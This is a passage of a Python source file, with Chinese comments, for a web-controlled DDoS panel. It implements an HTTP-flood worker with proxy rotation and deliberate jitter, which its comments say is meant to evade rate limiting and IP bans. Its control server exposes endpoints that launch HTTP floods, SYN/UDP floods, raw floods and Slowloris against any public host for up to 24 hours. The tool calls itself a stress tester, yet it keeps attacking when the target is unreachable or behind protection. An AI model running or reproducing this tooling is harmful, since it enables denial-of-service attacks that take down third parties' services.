        return 0, 0, latency, str(e)[:80]


# ========== Worker 线程 ==========
def worker_loop(target_parsed, method, deadline, timeout, use_proxy):
    """单个 worker：复用连接 + 代理轮换持续发送请求"""
    target_host = target_parsed.hostname
    target_port = target_parsed.port or (443 if target_parsed.scheme == "https" else 80)
    target_ssl = target_parsed.scheme == "https"
    base_path = target_parsed.path or "/"
    if target_parsed.query:
        base_path = base_path + "?" + target_parsed.query

    conn = None
    current_proxy = None
    req_count = 0
    # 每代理发5-15请求后换IP，微噪声模拟浏览
    reqs_per_conn = random.randint(5, 15) if use_proxy else random.randint(20, 60)
    conn_timeout = min(5.0, timeout * 0.6)
    fail_streak = 0
    # 代理模式微量噪声，直连无需
    jitter_min, jitter_max = (0.01, 0.06) if use_proxy else (0, 0)

    while not STATE.cancel.is_set() and time.monotonic() < deadline:
        if STATE.cancel.is_set():
            break

        try:
            # 连接复用 + 噪声延迟：平衡代理存活与速率指纹
            force_new = conn is None or req_count >= reqs_per_conn or fail_streak > 0

            if force_new:
                if conn:
                    try: conn.close()
                    except Exception: pass
                    conn = None

                # 退避等待
                if fail_streak >= 3:
                    for _ in range(int(min(fail_streak * 5, 40))):
                        if STATE.cancel.is_set() or time.monotonic() >= deadline:
                            break
                        time.sleep(0.05)
                    if STATE.cancel.is_set() or time.monotonic() >= deadline:
                        break

                # 获取代理（如果启用）
                if use_proxy:
                    new_proxy = PROXY_MGR.get_proxy()
                    if new_proxy is None:
                        time.sleep(1)
                        PROXY_MGR.refresh()
                        continue
                    current_proxy = new_proxy
                else:
                    current_proxy = None

                # 建立连接
                try:
                    if use_proxy and current_proxy:
                        conn = create_proxied_connection(
                            target_host, target_port, target_ssl, conn_timeout, current_proxy)
                    else:
                        conn = create_direct_connection(
                            target_host, target_port, target_ssl, conn_timeout)
                except Exception:
                    if current_proxy and use_proxy:
                        PROXY_MGR.mark_bad(current_proxy)
                        with STATE.lock:
                            STATE.proxy_switches += 1
                    conn = None
                    fail_streak += 1
                    continue

                req_count = 0
                reqs_per_conn = random.randint(5, 15) if use_proxy else random.randint(20, 60)
                fail_streak = 0

            # 请求间噪声延迟（模拟人类行为，绕过速率检测）
            if jitter_max > 0:
                jitter = random.uniform(jitter_min, jitter_max)
                time.sleep(jitter)

            # 构造路径和 body
            if method in ("GET", "RANDOM", "BOT", "COOKIE", "NULL", "STRESS"):
                sep = "&" if "?" in base_path else "?"
                path = base_path + sep + _rand_params()
                body = None
            elif method == "POST":
                sep = "&" if "?" in base_path and random.random() > 0.5 else "?"
                path = base_path + sep + _rand_params() if random.random() > 0.5 else base_path
                body = urllib.parse.urlencode({_rand_str(8): _rand_str(20)}).encode()
            else:
                path = base_path
                body = None

            headers = build_headers(method, target_host)
            code, size, latency, err = make_request(
                conn, method, path, headers, body, use_proxy and not target_ssl,
                (target_host, target_port))

            # 记录结果
            with STATE.lock:
                STATE.completed += 1
                if 200 <= code < 400:
                    STATE.succeeded += 1
                elif code > 0:
                    STATE.failed += 1
                else:
                    STATE.failed += 1
                    STATE.conn_errors += 1
                STATE.bytes_recv += size
                STATE.latencies.append(latency)
                STATE.status_codes[str(code) if code else err[:20]] = \
                    STATE.status_codes.get(str(code) if code else err[:20], 0) + 1

            req_count += 1

            # 代理模式下达到上限就主动断开（下次循环换代理）
            if use_proxy and req_count >= reqs_per_conn:
                try: conn.close()
                except Exception: pass
                conn = None
                with STATE.lock:
                    STATE.proxy_switches += 1

        except (HTTPException, socket.error, ssl.SSLError, OSError, ConnectionError) as e:
            if conn:
                try: conn.close()
                except Exception: pass
            conn = None
            if current_proxy and use_proxy:
                PROXY_MGR.mark_bad(current_proxy)
                with STATE.lock:
                    STATE.proxy_switches += 1
            fail_streak += 1
            with STATE.lock:
                STATE.completed += 1
                STATE.failed += 1
                STATE.conn_errors += 1
                STATE.latencies.append(0)
                ek = type(e).__name__
                STATE.status_codes[ek] = STATE.status_codes.get(ek, 0) + 1
            time.sleep(0.01)

    if conn:
        try: conn.close()
        except Exception: pass


# ========== 攻击主控 ==========
def run_attack(config):
    target = config["target"]
    method = config["method"]
    concurrency = min(config["concurrency"], SAFE_CONCURRENCY)
    duration = config["duration"]
    timeout = config["timeout"]
    use_proxy = config.get("useProxy", False)

    STATE.config = {**config, "actualConcurrency": concurrency}
    STATE.use_proxy = use_proxy
    STATE.proxy_count = PROXY_MGR.count

    target_parsed = urllib.parse.urlsplit(target)
    target_host = target_parsed.hostname
    target_port = target_parsed.port or (443 if target_parsed.scheme == "https" else 80)
    target_ssl = target_parsed.scheme == "https"

    # 如果启用代理，先刷新代理池
    if use_proxy:
        PROXY_MGR.refresh()
        STATE.proxy_count = PROXY_MGR.count
        print(f"[代理] 启用代理模式，可用代理: {STATE.proxy_count}")

    # 攻击前连通性检查（代理模式用代理检查）
    try:
        if use_proxy and PROXY_MGR.count > 0:
            px = PROXY_MGR.get_proxy()
            check_conn = create_proxied_connection(target_host, target_port, target_ssl, 8, px)
        else:
            check_conn = create_direct_connection(target_host, target_port, target_ssl, 5)

        check_path = target_parsed.path or "/"
        if target_parsed.query:
            check_path = check_path + "?" + target_parsed.query
        check_conn.request("GET", check_path,
                           headers={"User-Agent": UA_POOL[0], "Host": target_host, "Connection": "close"})
        check_resp = check_conn.getresponse()
        check_resp.read(4096)
        check_conn.close()
        print(f"[连通检查] {target} → HTTP {check_resp.status} ✓{' (via proxy)' if use_proxy else ''}")
    except Exception as e:
        if use_proxy:
            # 代理模式：连通检查失败也继续攻击（代理可能不稳定）
            print(f"[连通检查] 代理检查超时，继续攻击... ({e})")
        else:
            # 直连模式：连通检查失败也继续攻击（可能有 Cloudflare 等防护）
            print(f"[连通检查] {target} → 不可达（继续攻击）⚠ ({e})")

    deadline = time.monotonic() + duration

    try:
        with ThreadPoolExecutor(max_workers=concurrency, thread_name_prefix="ddos") as executor:
            futures = [
                executor.submit(worker_loop, target_parsed, method, deadline, timeout, use_proxy)
                for _ in range(concurrency)
            ]
            for future in as_completed(futures):
                try: future.result()
                except Exception: pass

        with STATE.lock:
            STATE.status = "stopped" if STATE.cancel.is_set() else "completed"
            STATE.finished_at = time.time()
    except Exception as exc:
        with STATE.lock:
            STATE.status = "failed"
            STATE.error = str(exc)
            STATE.finished_at = time.time()


# ========== 参数验证 ==========
def parse_target(url_raw):
    if not url_raw.startswith("http://") and not url_raw.startswith("https://"):
        # 先试 HTTPS，1秒连不上就换 HTTP
        test_url = "https://" + url_raw
        try:
            parsed = urllib.parse.urlsplit(test_url)
            host = parsed.hostname
            port = parsed.port or 443
            s = socket.create_connection((host, port), timeout=1)
            s.close()
            url_raw = test_url
        except Exception:
            url_raw = "http://" + url_raw
    parsed = urllib.parse.urlsplit(url_raw)
    if not parsed.hostname:
        raise ValueError("无效的目标 URL")
    hostname = parsed.hostname.lower()
    blocked = ["localhost", "127.0.0.1", "0.0.0.0", "[::1]"]
    if hostname in blocked:
        raise ValueError(f"禁止对内网地址 {hostname} 压测")
    if hostname.startswith(("10.", "172.16.", "192.168.")):
        raise ValueError(f"禁止对内网地址 {hostname} 压测")
    path = parsed.path or "/"
    return urllib.parse.urlunsplit((parsed.scheme.lower(), parsed.netloc.lower(), path, parsed.query, ""))


def validate_config(payload):
    target = parse_target(str(payload.get("target", "")).strip())
    method = str(payload.get("method", "GET")).strip().upper()
    if method not in ATTACK_METHODS:
        raise ValueError(f"不支持的方法: {method}")

    use_proxy = bool(payload.get("useProxy", False))

    def bounded(name, default, lo, hi):
        try:
            v = int(payload.get(name, default))
        except (TypeError, ValueError):
            raise ValueError(f"{name} 必须是整数")
        if not lo <= v <= hi:
            raise ValueError(f"{name} 需在 {lo}~{hi} 之间")
        return v

    limit = SAFE_CONCURRENCY  # 代理模式也允许满并发
    return {
        "target": target,
        "method": method,
        "useProxy": use_proxy,
        "concurrency": bounded("concurrency", 50, 1, limit),
        "duration": bounded("duration", 30, 1, 86400),
        "timeout": bounded("timeout", 10, 1, 30),
    }


# ========== HTTP 服务器 ==========
class Handler(BaseHTTPRequestHandler):
    server_version = "DDoSPanel/4.0"

    def log_message(self, fmt, *args):
        print(f"[{self.log_date_time_string()}] {fmt % args}")

    def _json(self, code, data):
        body = json.dumps(data, ensure_ascii=False).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.end_headers()

    def do_GET(self):
        if self.path == "/api/status":
            self._json(200, {
                "run": STATE.snapshot(),
                "l4": L4_STATE.snapshot(),
                "slowloris": SLOWLORIS_STATE.snapshot(),
                "raw": RAW_STATE.snapshot(),
                "methods": {k: {"name": v["name"], "desc": v["desc"], "icon": v["icon"]}
                           for k, v in ATTACK_METHODS.items()},
                "proxyPool": {"count": PROXY_MGR.count, "sources": list(PROXY_MGR._source_stats.keys()),
                             "stats": PROXY_MGR._source_stats},
            })
            return
        if self.path in ("/", "/index.html"):
            body = (STATIC_DIR / "index.html").read_bytes()
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store")
            self.end_headers()
            self.wfile.write(body)
            return
        self.send_error(404)

    def do_POST(self):
        if self.path == "/api/stop":
            STATE.cancel.set()
            L4_STATE.cancel.set()
            self._json(200, {"message": "停止信号已发送"})
            return
        if self.path == "/api/refresh-proxy":
            threading.Thread(target=PROXY_MGR.refresh, daemon=True).start()
            time.sleep(2)
            self._json(200, {"message": "代理池已刷新", "count": PROXY_MGR.count})
            return
        if self.path == "/api/l4/start":
            self._handle_l4_start()
            return
        if self.path == "/api/l4/stop":
            L4_STATE.cancel.set()
            self._json(200, {"message": "L4 停止信号已发送"})
            return
        if self.path == "/api/raw/start":
            self._handle_raw_start()
            return
        if self.path == "/api/raw/stop":
            RAW_STATE.cancel.set()
            self._json(200, {"message": "Raw Flood 已停止"})
            return
        if self.path == "/api/slowloris/start":
            self._handle_slowloris_start()
            return
        if self.path == "/api/slowloris/stop":
            if SLOWLORIS_STATE._proc:
                SLOWLORIS_STATE._proc.terminate()
            SLOWLORIS_STATE.status = "stopped"
            self._json(200, {"message": "Slowloris 已停止"})
            return
        if self.path != "/api/start":
            self.send_error(404)
            return
        try:
            length = int(self.headers.get("Content-Length", "0"))
            if not 1 <= length <= 16384:
                raise ValueError("请求体大小无效")
            payload = json.loads(self.rfile.read(length))
            config = validate_config(payload)
            with STATE.lock:
                if STATE.status == "running":
                    raise RuntimeError("已有压测任务在运行，请先停止")
                STATE.reset()
                STATE.cancel.clear()
                STATE.status = "running"
                STATE.target = config["target"]
                STATE.method = config["method"]
                STATE.use_proxy = config["useProxy"]
                STATE.started_at = time.time()
                STATE.config = config
                t = threading.Thread(target=run_attack, args=(config,), daemon=True)
                STATE.worker = t
                t.start()
            self._json(202, {
                "message": f"已启动 {ATTACK_METHODS[config['method']]['name']} | "
                          f"并发:{config['concurrency']} | {config['duration']}s"
                          f"{' | 🔄代理模式' if config['useProxy'] else ''}",
                "config": config,
            })
        except RuntimeError as exc:
            self._json(409, {"error": str(exc)})
        except (ValueError, json.JSONDecodeError) as exc:
            self._json(400, {"error": str(exc)})



    def _handle_raw_start(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
            if not 1 <= length <= 16384: raise ValueError("请求体大小无效")
            payload = json.loads(self.rfile.read(length))
            config = validate_raw_config(payload)
            with RAW_STATE.lock:
                if RAW_STATE.status == "running":
                    raise RuntimeError("Raw Flood 已在运行")
                RAW_STATE.reset()
                RAW_STATE.cancel.clear()
                RAW_STATE.status = "running"
                RAW_STATE.started_at = time.time()
                t = threading.Thread(target=run_raw_flood, args=(config,), daemon=True)
                t.start()
            self._json(202, {"message": f"Raw Flood 已启动 | {config['threads']}线程 → {config['target']}", "config": config})
        except RuntimeError as exc: self._json(409, {"error": str(exc)})
        except Exception as exc: self._json(400, {"error": str(exc)})

    def _handle_slowloris_start(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
            if not 1 <= length <= 16384: raise ValueError("请求体大小无效")
            payload = json.loads(self.rfile.read(length))
            config = validate_slowloris_config(payload)
            with SLOWLORIS_STATE.lock:
                if SLOWLORIS_STATE.status == "running":
                    raise RuntimeError("Slowloris 已在运行")
                SLOWLORIS_STATE.reset()
                SLOWLORIS_STATE.status = "running"
                SLOWLORIS_STATE.started_at = time.time()
                t = threading.Thread(target=run_slowloris, args=(config,), daemon=True)
                t.start()
            self._json(202, {"message": f"Slowloris 已启动 | {config['connections']}连接 → {config['target']}:{config['port']}", "config": config})
        except RuntimeError as exc: self._json(409, {"error": str(exc)})
        except Exception as exc: self._json(400, {"error": str(exc)})

    def _handle_l4_start(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
            if not 1 <= length <= 16384:
                raise ValueError("请求体大小无效")
            payload = json.loads(self.rfile.read(length))
            config = validate_l4_config(payload)
            with L4_STATE.lock:
                if L4_STATE.status == "running":
                    raise RuntimeError("已有 L4 任务在运行，请先停止")
                L4_STATE.reset()
                L4_STATE.cancel.clear()
                L4_STATE.status = "running"
                L4_STATE.started_at = time.time()
                t = threading.Thread(target=run_l4_attack, args=(config,), daemon=True)
                L4_STATE.worker = t
                t.start()
            mode_name = "TCP SYN Flood" if config["mode"] == "syn" else "UDP Flood"
            self._json(202, {
                "message": f"已启动 {mode_name} | 目标:{config['target']}:{config['port']} | 线程:{config['threads']} | {config['duration']}s",
                "config": config,
            })
        except RuntimeError as exc:
            self._json(409, {"error": str(exc)})
        except (ValueError, json.JSONDecodeError) as exc:
            self._json(400, {"error": str(exc)})


if __name__ == "__main__":
    print("=" * 60)
    print("  ⚡ DDoS 压力测试面板 v4.0 — 代理轮换版")
    print("  基于 MHDDoS Layer7 + proxy.scdn.io 代理池")
    print("=" * 60)
    print(f"  面板地址:     http://{HOST}:{PORT}")
    print(f"  系统FD上限:    {FD_LIMIT}")
    print(f"  安全并发上限:  {SAFE_CONCURRENCY}")
    print(f"  代理API:       {PROXY_API}")
    print(f"  攻击方法:      {', '.join(ATTACK_METHODS)}")
    print("  核心: TCP复用 · 代理轮换 · 自动退避 · IP封禁对抗")
    print("=" * 60)

    # 预加载代理（异步，不阻塞启动）
    threading.Thread(target=PROXY_MGR.refresh, daemon=True).start()

    ThreadingHTTPServer((HOST, PORT), Handler).serve_forever()
